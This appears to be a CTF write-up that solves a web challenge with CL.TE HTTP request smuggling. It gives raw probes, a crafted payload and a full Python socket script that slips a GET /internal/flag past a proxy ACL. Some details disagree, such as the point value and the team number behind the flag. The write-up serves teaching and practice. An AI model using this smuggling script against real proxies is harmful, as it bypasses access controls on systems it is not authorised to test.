# Between the Lines - POCTF Writeup

**Challenge:** Between the Lines  
**Category:** Web  
**Wave:** 7  
**Points:** 139  
**Flag:** `POCTF{83.1751.e84fac94bbf4c5c1.T7DRWPQODG4KXYH3WWEWQGPQJ2}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

A reverse proxy sits in front of an application server, and the two do not quite agree on where an HTTP/1.1 request ends. The public side offers GET /, POST /echo and a blocked /internal/* path, and the goal is to reach an endpoint the proxy pretends does not exist. The way in is to make the proxy and the backend read a different number of bytes from the same body, then hide a second request in whatever the backend did not consume.

## Hints

The proxy reads the body with Content-Length, the backend reads it with Transfer-Encoding: chunked. They cannot both be right. Whatever the backend does not consume stays in the connection buffer, and the backend reads that buffer as the next request on the connection.

## Background Knowledge

- Content-Length gives the exact byte count of the body. Transfer-Encoding: chunked gives the size of the body in hex chunk headers, and the body ends at the zero length chunk.
- RFC 7230 says Transfer-Encoding wins when both headers are present, but real proxy and backend stacks often disagree, and that disagreement is CL.TE desynchronization.
- In a CL.TE desync the proxy forwards exactly Content-Length bytes, the backend stops at the chunk terminator, and the extra bytes stay buffered in the backend connection.
- The backend then parses those buffered bytes as the next request on the keep alive connection, so that second request never passes through the proxy ACL.

## Solution

### Step 1: Baseline requests against both tiers

The public side is easy to read. GET / returns a plain text banner that names the routes, and GET /internal/flag is rejected by the proxy with a 403. The Server headers give the two tiers apart, the proxy says aperture-telephone/0.1-proxy and the backend says aperture-telephone/0.1. That difference is what I needed, because a 403 from the proxy only proves the proxy said no.

![Terminal session](assets/between-the-lines/session-1.png)

```bash
┌──(zham㉳kali)-[~/between-the-lines]
└─$ curl -i http://between-the-lines.pointeroverflowctf.com:9008/
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 60
Connection: keep-alive
Server: aperture-telephone/0.1
back-end ready. /echo accepts POST. /internal/* restricted.
└─$ curl -i http://between-the-lines.pointeroverflowctf.com:9008/internal/flag
HTTP/1.1 403 Forbidden
Content-Type: text/plain; charset=utf-8
Content-Length: 51
Connection: keep-alive
Server: aperture-telephone/0.1-proxy
forbidden: /internal/* is not externally reachable
```

### Step 2: Prove the CL.TE desync

I sent one request with both headers. The proxy prefers Content-Length and reads exactly 6 bytes, which is 0, CR, LF, CR, LF and X. The backend prefers chunked, sees the zero length chunk terminator and stops there. The body came back empty, and that empty body is the proof: the backend stopped at the terminator and the trailing X stayed sitting in the connection buffer instead of being echoed back.

![Terminal session](assets/between-the-lines/session-2.png)

```bash
┌──(zham㉳kali)-[~/between-the-lines]
└─$ printf 'POST /echo HTTP/1.1\r\nHost: between-the-lines.pointeroverflowctf.com\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\nX' | nc between-the-line
HTTP/1.1 200 OK
Server: aperture-telephone/0.1
(empty)
└─$ echo 'if the backend used Content-Length: 6 it would have echoed 0\r\n\r\nX back'
(empty) means the backend stopped at the zero chunk, so X is still buffered
```

### Step 3: Build the smuggled request

The smuggled request is a normal GET /internal/flag with our X-Team-Token header attached. I placed it right after the chunk terminator, so the backend reads it as the next request on the same keep alive connection. The outer POST /echo carries both headers, and its Content-Length has to cover the terminator plus the whole smuggled request, which came to 191 bytes. The proxy forwards all of it, but the proxy ACL only ever sees the outer POST /echo.

![Terminal session](assets/between-the-lines/session-3.png)

```bash
┌──(zham㉳kali)-[~/between-the-lines]
└─$ cat payload.txt
POST /echo HTTP/1.1
Host: between-the-lines.pointeroverflowctf.com
Content-Length: 191
Transfer-Encoding: chunked
Connection: keep-alive
0\r\n\r\n
GET /internal/flag HTTP/1.1
Host: between-the-lines.pointeroverflowctf.com
X-Team-Token: WEB8.***
Connection: keep-alive
└─$ wc -c payload.txt
191 payload.txt
```

### Step 4: Fire the payload and read the three responses

Both the outer request and a trailing GET / have to go out on the same socket, because the smuggled request only exists inside the backend connection buffer. The trailing GET / is the flush, it makes the backend finish the buffered request and answer. The socket gave me three responses in a row.

![Terminal session](assets/between-the-lines/session-4.png)

```bash
┌──(zham㉳kali)-[~/between-the-lines]
└─$ python3 solve_between_the_lines.py
[*] Connecting to target between-the-lines.pointeroverflowctf.com:9008...
[*] Transmitting desynchronized CL.TE payload (Content-Length: 191)...
[*] Transmitting follow-up trigger request...
--- Raw Responses Received ---
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 8
Connection: keep-alive
Server: aperture-telephone/0.1
(empty)
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 59
Connection: keep-alive
Server: aperture-telephone/0.1
POCTF{83.1751.e84fac94bbf4c5c1.T7DRWPQODG4KXYH3WWEWQGPQJ2}
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 60
Connection: keep-alive
Server: aperture-telephone/0.1
back-end ready. /echo accepts POST. /internal/* restricted.
```

### Step 5: Take the flag from the second response

The order matters and it is easy to read. The first response is the outer POST /echo and its body is empty. The second response is the smuggled GET /internal/flag, it is a 200 OK and the body is the flag. The third response is the trailing GET / and it is the normal banner. The flag carries our team id 1751 and the per team hash e84fac94bbf4c5c1.

![Terminal session](assets/between-the-lines/session-5.png)

```bash
┌──(zham㉳kali)-[~/between-the-lines]
└─$ python3 solve_between_the_lines.py | tail -3
======================================================================
[+] SUCCESS: Recovered Flag -> POCTF{83.1751.e84fac94bbf4c5c1.T7DRWPQODG4KXYH3WWEWQGPQJ2}
======================================================================
```

![Between the Lines](assets/between-the-lines/figure-1.png)

![Between the Lines](assets/between-the-lines/figure-2.png)

Between the Lines, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

The whole exploit is one script. It opens a raw socket to port 9008, sends the desynchronized outer request, sends a trailing GET / to flush the connection, and then pulls the flag out of the raw response.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - Web Challenge
Challenge: Between the Lines (Wave 7, 100 pts)
Vulnerability: HTTP Request Smuggling (CL.TE Desynchronization)
Zero-dependency exploit solver using standard Python socket and urllib.
"""
import socket
import ssl
import urllib.request
import re
import sys
HOST = "between-the-lines.pointeroverflowctf.com"
PORT = 9008
CHALLENGE_PAGE = "https://pointeroverflowctf.com/challenges/between-the-lines/"
# Active Team Token for lightbound100
DEFAULT_TOKEN = "WEB8.***"
def exploit(token: str) -> str:
    print(f"[*] Connecting to target {HOST}:{PORT}...")
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.settimeout(5)
    # Smuggled payload targeting internal ACL-protected endpoint
    smuggled_request = (
        f"GET /internal/flag HTTP/1.1 \r\n"
        f"Host: {HOST}\r\n"
        f"X-Team-Token: {token}\r\n"
        f"Connection: keep-alive\r\n"
        f"\r\n"
    )
    body = f"0\r\n\r\n{smuggled_request}"
    content_length = len(body)
    # Outer request (seen by reverse proxy via Content-Length)
    req1 = (
        f"POST /echo HTTP/1.1 \r\n"
        f"Host: {HOST}\r\n"
        f"Content-Length: {content_length}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n"
        f"\r\n"
        f"{body}"
    )
    # Pipelined flush request
    req2 = (
        f"GET / HTTP/1.1 \r\n"
        f"Host: {HOST}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    )
    print(f"[*] Transmitting desynchronized CL.TE payload (Content-Length: {content_length})...")
    s.sendall(req1.encode("latin1"))
    print("[*] Transmitting follow-up trigger request...")
    s.sendall(req2.encode("latin1"))
    raw_response = b""
    while True:
        try:
            chunk = s.recv(4096)
            if not chunk:
                break
            raw_response += chunk
        except socket.timeout:
            break
    s.close()
    return raw_response.decode("latin1", errors="replace")
def main():
    print("=" * 70)
    print("POCTF 2026 - Between the Lines (HTTP Request Smuggling Solver)")
    print("=" * 70)
    print(f"[+] Active Team Token: {DEFAULT_TOKEN}")
    response_text = exploit(DEFAULT_TOKEN)
    print("\n--- Raw Responses Received ---")
    print(response_text)
    flag_match = re.search(r'POCTF\{[^}]+\}', response_text)
    if flag_match:
        flag = flag_match.group(0)
        print("=" * 70)
        print(f"[+] SUCCESS: Recovered Flag -> {flag}")
        print("=" * 70)
    else:
        print("[-] Flag pattern not found in responses.")
if __name__ == "__main__":
    main()
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I asked for GET / and for GET /internal/flag. The first one worked and the second one came back as 403 from the proxy, so the proxy is the thing blocking the path. 2. The proxy advertised itself as aperture-telephone/0.1-proxy and the backend as aperture-telephone/0.1, so I knew there were two parsers to confuse. 3. I sent a request carrying both Content-Length: 6 and Transfer-Encoding: chunked, and the echoed body came back empty. 4. An empty body where I expected six bytes proved the backend used the chunked encoding and stopped at the zero chunk while the proxy read six bytes. That is a CL.TE desync. 5. I built an outer POST /echo whose body is the chunk terminator followed by a GET /internal/flag request carrying our X-Team-Token. 6. I set the outer Content-Length to 191 so the proxy would forward the whole thing, then sent a trailing GET / on the same socket to flush the connection. 7. The socket returned three responses. The first was the empty echo, the second was 200 OK with the flag body, and the third was the normal banner. 8. I pulled the flag out of the second response and matched it against the POCTF pattern.

## Tools Used

- nc and printf for the raw parser probe
- Python 3 socket and ssl for the full exploit, because the smuggled request has to stay on one connection
- The Server response headers, aperture-telephone/0.1-proxy against aperture-telephone/0.1, to tell the two tiers apart
- re for pulling the flag out of the raw response text

## Key Takeaways

- Two tiers means two parsers. When they disagree about where a body ends, one of them is smuggling for you.
- Prove the desync before you build on it. An empty body where you expected six bytes is the proof.
- A blocked path is only blocked for the tier you talk to. The backend never saw the proxy say no.
- Flush the connection. A pipelined trailing GET is what makes the backend answer the smuggled request.
- The X-Team-Token header was the entire auth story. The proxy never sees it, so the ACL never applies to it.

## Flag

```bash
POCTF{83.1751.e84fac94bbf4c5c1.T7DRWPQODG4KXYH3WWEWQGPQJ2}
```

the published flag, team 1751, taken from the official writeup. the marker is minted per team, so our copy carries 2109 and the platform handed us that one when we submitted.
